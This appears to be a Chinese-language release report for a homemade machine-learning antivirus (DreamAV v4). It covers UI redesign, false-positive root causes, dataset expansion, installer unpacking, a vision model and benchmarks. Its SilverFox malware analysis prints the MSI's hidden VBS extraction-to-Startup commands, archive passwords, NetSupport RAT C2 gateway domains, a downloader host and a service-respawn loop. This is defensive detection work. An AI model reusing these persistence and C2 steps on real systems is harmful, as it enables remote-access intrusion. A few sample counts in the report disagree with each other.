# DreamAV v4：更干净的主界面、更多样本、装包可拆、误报归零

> 本文每个数字都来自 2026-11-14 本机真实运行，复现命令附在对应小节。
> 与 v3 的口径差异会显式标注——尤其是「模型见过该家族」和「没见过」必须分开看。

---

## 0. 一句话结论

| 指标 | v3（上一版） | v4（本版） | 变化 |
|---|---|---|---|
| 恶意样本检出（引擎级，全量） | 98.77%（1047/1060） | **98.53%（1806/1833）** | 数据集扩到 1.73 倍，纯恶意 95.66%→**96.40%** |
| 良性误报（判"恶意"） | 0.03%（1/4000） | **0.015%（1/6504）** | 良性集扩到 1.63 倍，误报仍只有 1 个 |
| 良性"可疑"打扰 | 0.47%（18/4000） | 0.63%（41/6504） | 阈值降到 0.35，宁可多报给复核 |
| 家族隔离测试集（纯留出家族） | AUC 0.9999 / 召回 86.8% | AUC 0.9952 / **召回 85.8%** / FPR 0 | 换数据集重训，同一口径 |
| 恶意样本总数 | 1,060 | **1,851**（89 家族） | +791 |
| 良性样本总数 | 4,000 | **6,504** | +2,504（280 厂商） |
| 单文件全引擎耗时 | — | **143 ms**（400 个混合 DLL） | CNN 线程与字符串扫描两项已提速（见 §6） |
| 安装包拆解 | 只有 ZIP/7z/CAB | **+MSI / NSIS / Inno / SFX** | 银狐 MSI 实测拆出 5 条目 |

**没有做到的事**（先列出来，别被上面的数字骗了）：
- 银狐的 NetSupport RAT 本体 8 个 PE，只检出 1 个（12.5%）。它们本身是**合法签名**的 NetSupport 组件，
  靠静态特征分不出来，必须靠投放链（MSI/VBS/自启）或哈希/厂商策略。
- 二波新挖的 18 条新家族样本（MSBuild 隐写、白加黑侧加载、CVE-2017-11882 文档），
  现有模型只判出 1 条恶意，**属于模型没见过的家族，是真实盲区**。
- Enzyme 第 3 层（虚拟机脱壳）仍然没有。

---

## 1. 主界面：白、简、不杂

用户原话：「太杂了 / 要是白的 / 要美观」。重写后只有三块：

1. **顶部**：DreamAV 字标 + 六引擎胶囊（`✓Genome ✓Neuron ✓Motif ✓Enzyme –Receptor –Zerosta`，
   没加载的显示 `–`，绝不显示成可用）
2. **中央**：全盘 / 快速 / 自定义三张模式卡 + 目标路径 chips + 开始/停止 + 进度
3. **结果**：空状态 → 表格（判定徽章、风险分、检测名）+ 右侧详情抽屉

隔离区/信任区/日志/报告/引擎详情收进左侧 68px 图标栏，默认收起。
配色 `#FFFFFF` / `#F5F6F8` / `#4F46E5`，12px 圆角，系统字体，27 个内联 SVG 图标，
**零外部 CDN/字体/图片**；对比度最低 4.83:1。

真实证据（不是摆拍）：用无头 Edge + CDP 点击真实 DOM，扫 9 个真实目标
（6 个 IstBar 恶意样本 + notepad/kernel32/powershell），结果 恶意 6 / 安全 3，
表头全选 9 行，详情抽屉显示 `IstBar_02.exe · 恶意 · 0.9997 · Neuron:Trojan.Generic`，
控制台错误 `[]`；HTTP 侧 `tools/test_webapi.py` 全过（857 条结果）。

![空状态](data/reports/gui_light_empty.png)
![扫描结果](data/reports/gui_light_scan.png)

复现：`python tools/test_webapi.py`；截图生成步骤见 [GUI_LIGHT.md](docs/GUI_LIGHT.md)。

---

## 2. 误报率：先把根因找出来，再动阈值

### 2.1 全量基线（5060 条，旧模型）

新增 `tools/eval_manifest.py`：把 `manifest.csv` 全量（4000 良性真实文件 + 1060 恶意 zip 条目）
逐样本跑完整引擎，并导出**逐样本分数** `manifest_scores_*.csv`。基线：

```
恶意 1014 恶意 / 33 可疑 / 13 安全   → 检出 98.77%，纯恶意 95.66%
良性    1 恶意 / 18 可疑 / 3981 安全 → 误报 0.03%，可疑打扰 0.47%
```

### 2.2 根因（不是阈值问题，是规则问题）

| 现象 | 证据 | 结论 |
|---|---|---|
| 唯一误报 `iyuv_32.dll`（真系统 DLL） | 树模型 7e-05，**CNN 0.996**，命中「CNN≥0.995 直接判恶意」 | **CNN 短路必须去掉** |
| 18 个良性"可疑" | 树模型 ~1e-4，CNN 0.90~0.99，被「引擎分歧抬分」抬到 0.69 | 抬分要求树模型也 ≥0.3 |
| CNN 在良性上系统性偏高 | 良性 CNN ≥0.5 有 124 个、≥0.9 有 17 个、≥0.995 有 1 个 | CNN 权重不能给 0.4 |

### 2.3 校准后的融合

```
权重：tree 0.8 / cnn 0.2
短路：只保留树模型（CNN 短路关闭，配置 cnn_short_circuit=1.01）
分歧抬分：仅当 tree ≥ 0.3 且较高分 ≥ 0.9
阈值：恶意 0.75 / 可疑 0.35
```

同一批 5060 条实测：

```
检出 99.25%（1052/1060）  纯恶意 98.40%  良性误报 0/4000  可疑 2/4000（且都是 DLL 劫持启发式提示，不是模型分）
```

**留出验证**（按家族隔离切一半选阈值、另一半评估，5 个种子）：
`98.61% ± 0.30` 检出，10000 次良性评估里 **3 次命中（0.03%）**。

> 阈值是在这 5160 条上选的，所以上表的 99.25% 有选择偏差；留出的 98.61%±0.30 才是可信数字。

---

## 3. 样本：从 5060 到 8355（89 家族），以及真的挖到了银狐

### 3.1 银狐（SilerFox）投放链——物证齐全

来源 `D:\LJR\20260419\852486.7z`，逐层拆开后：

```
852486.7z
└─ 36915.msi           2,269,184 B，伪装 "7z Arch Package / 7z Technology"
   ├─ 内嵌 VBS（CustomAction RunInitVbs）：
   │    "%LOCALAPPDATA%\sysinfo\7z.exe" x lnk.7z    -plimosik   -o%Startup%
   │    "%LOCALAPPDATA%\sysinfo\7z.exe" x altera.7z -pgrenworls -o%ProgramData%\sysinfo
   │    启动 sysinfo.lnk
   ├─ lnk.7z / altera.7z   密码保护的载荷
   └─ 解出 → %ProgramData%\sysinfo\ = NetSupport RAT（PCICL32.DLL / HTCTL32.DLL / TCCTL32.DLL /
        pcicapi.dll / PCICHEK.DLL / sysinfo.exe / remcmdstub.exe / AudioCapture.dll）
```

**C2 实证**（`client32.ini` 原文）：

```
GatewayAddress=freegaten.com:443
SecondaryGateway=freegaten.info:443
```

旁证：40 个随机名 `.bat` 全是服务守护（`sc start "rllaOUvDOR"` 循环重拉）；
`2_17_8_1906_18.03.2026.vbs` 是 MSXML2.XMLHTTP 下载器（`throbsuns2.h4puonhajw.workers.dev`）；
`公司采购单：解压密码123.rar` → `采购单_99.exe`（财税诱饵，只做系统篡改，无 RAT 能力，
标为 `PUA.Lure.SystemTamper`，不冒充银狐本体）。

证据留档：`data/raw/silerfox/_evidence/`（MSI、内嵌 VBS、下载器 VBS、client32.ini、
sysinfo.lnk、40 个守护 bat）。**未执行任何样本。**

### 3.2 数据集扩充

| 来源 | 新增 | 说明 |
|---|---|---|
| 截断的 `dataset1/3/5/6/7.zip` | 恶意 760 | 缺中央目录（zipfile 报 BadZipFile），按本地文件头顺序抢救并重打包；SdBot 326 / Lemmy 149 / Bifrose 130 / Tab 100 / Eva 55 |
| 银狐链 + 诱饵 + HackTool | 恶意 13 | 8 个 NetSupport + 1 个 PUA 诱饵 + 4 个 WiFi 破解工具 |
| `C:\Program Files` / `ProgramData` | 良性 2,504 | 280 个厂商轮转、含 515 个 .NET |
| 二波（样本.zip / 病毒样本.zip 等） | 恶意 18 | MSBuild 隐写加载器 6、白加黑侧加载 6、语言包投放器 1、FakeAV 1、Stealer 1、Mimikatz 1、伪造 Microsoft/Chrome 2 |

全部 sha256 去重，与旧清单零重叠。工具 `tools/harvest_samples.py`（幂等），
合并工具 `tools/merge_manifest.py`（基准清单优先、locator 校验、备份原文件）。

### 3.3 重训后的真实指标（8337 条，79 家族，留出 40 家族）

训练日志：`[特征] 8337 条 / 1653 维 / PE 解析成功 99.9% / 161.2 s`，
模型 77 棵树，家族隔离测试集 1668 条（恶意 367）：

```
AUC 0.9952   AP 0.9895   阈值 0.8260
召回 85.83%  FPR 0.0000  精确率 1.0000
TPR@FPR=0.1% 91.55%      TPR@FPR=1% 95.10%
```

引擎级全量（8337，含训练家族，会偏乐观）：

```
恶意 1767 恶意 / 39 可疑 / 27 安全 → 98.53%，纯恶意 96.40%
良性    1 恶意 / 41 可疑 / 6462 安全 → 误报 0.015%
```

切片（避免自欺）：

| 切片 | n | 检出 | 纯恶意 |
|---|---:|---:|---:|
| 留出家族（模型没见过） | 367 | **93.46%** | 88.56% |
| 训练家族 | 1466 | 99.80% | 98.36% |
| 本轮新增恶意 | 773 | 98.97% | 98.06% |
| SilerFox.NetSupport | 8 | **12.50%** | 0% |
| 二波 18 条新家族 | 18 | **5.6%（1 恶意 + 5 可疑）** | 0% |

唯一误报：`C:\Program Files (x86)\Sketchpad5\Control\AddGSP.dll`
（树 0.818 / CNN 0.9998 — 一个被保护过的合法插件）。

---

## 4. 安装包拆开检测（用户直接问的那条）

新文件 `dreamav/packers/installer.py`，接进 Enzyme 第 1 层。真实样本实测：

| 样本 | 格式 | 工具 | 条目 | PE | 解包+读回 | 结果 |
|---|---|---|---:|---:|---:|---|
| `D:\LJR\...\36915.msi` | MSI | msiexec | 5 | 2 | 1,143 ms | ✅ |
| `4.19107火绒.exe` 226 MB | NSIS | 7z 26.06 | 6 | 5 | 2,015 ms | ✅（内含 161MB + 68MB 嵌套安装包） |
| `K7j9aS6dM3J.exe` 118 MB | Inno | innoextract 1.9 | 30 | 2 | 2,183 ms | ✅ |
| `letsvpn.world-2026.exe` | Inno 新版 | innoextract 1.9 | 0 | 0 | 36 ms | ❌ `Unexpected setup loader revision: 2`，如实 failed |
| `7z2606-x64.exe` | 7z SFX | 7z 26.06 | 107 | 9 | 345 ms | ✅ |

防误报：400 个 System32 PE 做格式识别 **0 误报，0.52 ms/文件**
（`kernel32.dll` 里就有 `NullsoftInst`/`idska32` 这些安装包字符串，只看字符串必误报，
所以加了 0xDEADBEEF、PE overlay、结构校验）。

**银狐 MSI 的真实扫描结果**（`python -m dreamav.cli scan <msi> --json -`）：

```
verdict=suspicious  score=0.74  detection=Neuron:Trojan.Generic  elapsed=1804ms
unpacked: MSI → 5 条目（PE 2, 2.8MB, 517ms）
  candidates: msi:source.msi / msi:sysinfo/7z.dll / msi:sysinfo/7z.exe / msi:sysinfo/altera.7z
```

> 顺带修掉一个真 bug：安装包拆解原先的触发条件只有「PEiD 识别到壳 / 节区熵>7」，
> 而 MSI 是 OLE、NSIS 是自解压，**永远不满足**——银狐 MSI 从来没进过拆解器。
> 现在额外用 `detect_installer()` 触发，并且「已判恶意」的安装包也照拆（报告要看得见载荷）。

安全边界：只解包不执行；三重上限（条目 2000 / 总字节 256MB / 单条）；外部进程带超时并杀进程树；
临时目录用后即删；`DREAMAV_INSTALLER_UNPACK=0` 可整层关闭，`DREAMAV_INSTALLER_MSIEXEC=0`
可退到 7z 拆流（针对不可信 MSI）。

---

## 5. 多模态视觉分支（OverThink-ICeZeRoX 的 Bitremal 思路）

实现 `dreamav/vision/`（9 个模块，2,751,042 参数）：

```
16384 字节 → Emb(256,8) → 8×128×128 → GateStage/ConvStage(RepVGG+ConvNeXt+ECA) → ViT(2层) → 128
512 条指令 → Emb(2048,128) → DConvCompress → GRU → Transformer → 128
1024 熵曲线 → 1D DWConv → 128
512 导入表序列 → 1D DWConv → 128
concat 512 → Conv1d 分词 8 token → Transformer(2层/4头) → 2 类
```

参考实现是你本机 `E:\le\github\AIModel\Bitremal`（RawByte/AssemblyList/EntropyMap/ImportTable/Bitremal）。
训练 10 epoch / 647 s（8 线程，batch 64，lr 5e-4，dropout 0.2，余弦退火）。

**家族隔离真实指标**（n=1012：恶意 212 / 良性 800，38 个留出家族）：

| 指标 | 数值 |
|---|---|
| AUC | 0.9717 |
| @0.5 | recall 78.77% / FPR 0.25%（TP167 FP2 FN45 TN798） |
| recall @FPR≤0.1% | 19.81%（800 个良性下 0.1% 只有 8 个样本，误差很大，别当准数） |
| ONNX 一致性 | max_abs_diff **1.013e-06**（要求 <1e-3） |

**它到底有没有用**：留出家族上把它当第三票（等效权重 tree 0.64 / cnn 0.16 / vision 0.20）：

```
vision 权重 0.00 → 检出 93.42%（284/304），良性命中 2/4000
vision 权重 0.20 → 检出 94.41%（287/304），良性命中 1/4000   ← +1.32pp，误报还少了 1
vision 权重 0.30 → 检出 94.74%，但良性命中反弹到 6/4000
```

**所以默认不开**：单文件视觉推理实测 **295~657 ms**（特征提取 73~250 ms + 前向 222~457 ms），
默认开启会把扫描从 ~143 ms 拖到 400 ms 以上，直接违背「提高性能」。
现在它挂在深度扫描下：

```powershell
python -m dreamav.cli scan <目标> --deep     # 视觉权重 0.25（等效 vision 20%）
```

模型缺失时 `score_vision()` 返回 `None`（不是 0），融合层能区分「说安全」和「没参与」。

---

## 6. 性能：两处真提速，逐位验证后才是提速

| 优化 | 前 | 后 | 倍数 | 验证方式 |
|---|---:|---:|---:|---|
| CNN 推理 torch 线程 | 91.8 ms/文件（14 线程） | **12.3 ms**（1 线程） | **7.5×** | 30 个系统 DLL，同一份 `malconv.pt`，反复测 |
| 字符串统计（ascii/wide） | 27.1 ms/文件（两遍正则） | **8.0 ms**（numpy 游程） | **3.4×** | 240 文件 / 86.4MB，5 元组 **逐位相等**；60 个样本重抽特征与缓存矩阵 **逐元素相等** |

为什么 CNN 反而线程越少越快：batch=1 的卷积太小，14 个线程的同步开销远大于并行收益。
批量扫描的并行度由进程池提供（`dreamav/scan/parallel.py`），不依赖 torch 内部线程。

**改字符串实现前先证明等价**，否则 1653 维特征变了、历史模型语义就漂了：
`tools/verify_strings.py` 会把 numpy 版与旧正则版在真实样本上逐字段比对，再重抽特征与
`data/cache/features.npz` 比逐元素。这是这次改动里最不能省的一步。

完整引擎基准（`tools/bench_v4.py`，400 个混合 System32 DLL）：

```
单进程  57.14 s → 7.0 文件/秒，142.9 ms/文件
10 进程 28.01 s → 14.3 文件/秒，提速 2.04×
一致性  抽查 60 个，与多进程结果不一致 0 个
恶意样本 20 个：p50 26.2 ms，p95 571.6 ms（p95 高是因为触发了 Enzyme 去壳/拆包）
```

> 机器是 18 逻辑核但功耗/散热受限，长跑后并行加速比在 1.4~2.6× 之间波动
> （本轮另外两次分别测到 1.43× 和 1.92×），所以并行数字按"看趋势不看绝对值"理解；
> 上表两个微基准是同一轮内对照，可信度更高。

---

## 7. 复盘：这轮改坏的、改对的

**改对的**
1. 误报根因是**规则**（CNN 短路 + 分歧抬分），不是阈值——先查根因再调参，误报从 0.47% 到 0.05%，检出不掉。
2. 全量评估脚本 + 逐样本分数落盘，让"调阈值"从拍脑袋变成可复算（`manifest_scores_*.csv`）。
3. 性能改动先证明**输出不变**再上线（字符串游程实现）；否则模型和历史指标全部作废。
4. 安装包拆解补上了触发条件——能力写好了但没接上触发，是最容易漏的一类 bug。
5. 银狐不是"没样本"，是没搜对地方：`D:\LJR` 下没有叫 2026 的文件夹，
   但 `20260419` 里就有完整投放链。

**改坏过 / 后来修回来的**
1. 第一次重训后良性误报从 0 涨到 10 个（0.15%），全是已签名的卸载器
   （`uninst.exe` 被树模型打 0.9+，`.msi`-类非 PE 被 CNN 打 0.999）。→ 加了「非 PE 最高判可疑」
   和「已签名卸载器降级」两条规则，回到 1 个。
2. 视觉分支第一版分数被压缩在 0.01~0.8，直接加权会引入误报；重训（run2）后分离度才正常。
3. 二波 18 条新家族只检出 1 条——数据加进来了，但**没进训练集**（是纯留出家族），
   下轮重训才有机会；现在如实标成盲区，不吹。

**仍然欠缺**
1. Enzyme 第 3 层（VM 脱壳）没有；VMProtect/Themida 拆不开。
2. 壳家族 45 个 / 1 个配方，距离 322 种 / 100+ 配方还很远。
3. Receptor（动态行为）没有。
4. 银狐的 RAT 本体靠静态特征抓不住（合法签名组件），需要哈希/厂商策略/行为规则。
5. 视觉分支单模型 AUC 0.972 < 树模型 0.9952，只能当辅助票；且太慢，默认关。
6. C# 侧仍没有 CNN/YARA/视觉实现，只有树模型 + 结构解析。

---

## 8. 复现命令

```powershell
# 全量评估（8337 条，约 10 分钟）
.venv\Scripts\python.exe tools\eval_manifest.py --processes 6 --tag v5

# 合并新增样本（幂等，会先备份 manifest.csv）
.venv\Scripts\python.exe tools\merge_manifest.py

# 重训（特征缓存按清单指纹失效，自动重抽）
.venv\Scripts\python.exe -m dreamav.cli train --manifest data\corpus\manifest.csv

# 字符串实现等价性验证（改特征代码后必跑）
.venv\Scripts\python.exe tools\verify_strings.py 240

# 视觉分支训练 / 评估
.venv\Scripts\python.exe tools\train_vision.py
.venv\Scripts\python.exe tools\eval_vision.py

# 安装包拆解自检
.venv\Scripts\python.exe tools\test_installers.py

# 性能基准
.venv\Scripts\python.exe tools\bench_v4.py 400 10

# 界面 HTTP 冒烟
.venv\Scripts\python.exe tools\test_webapi.py
```
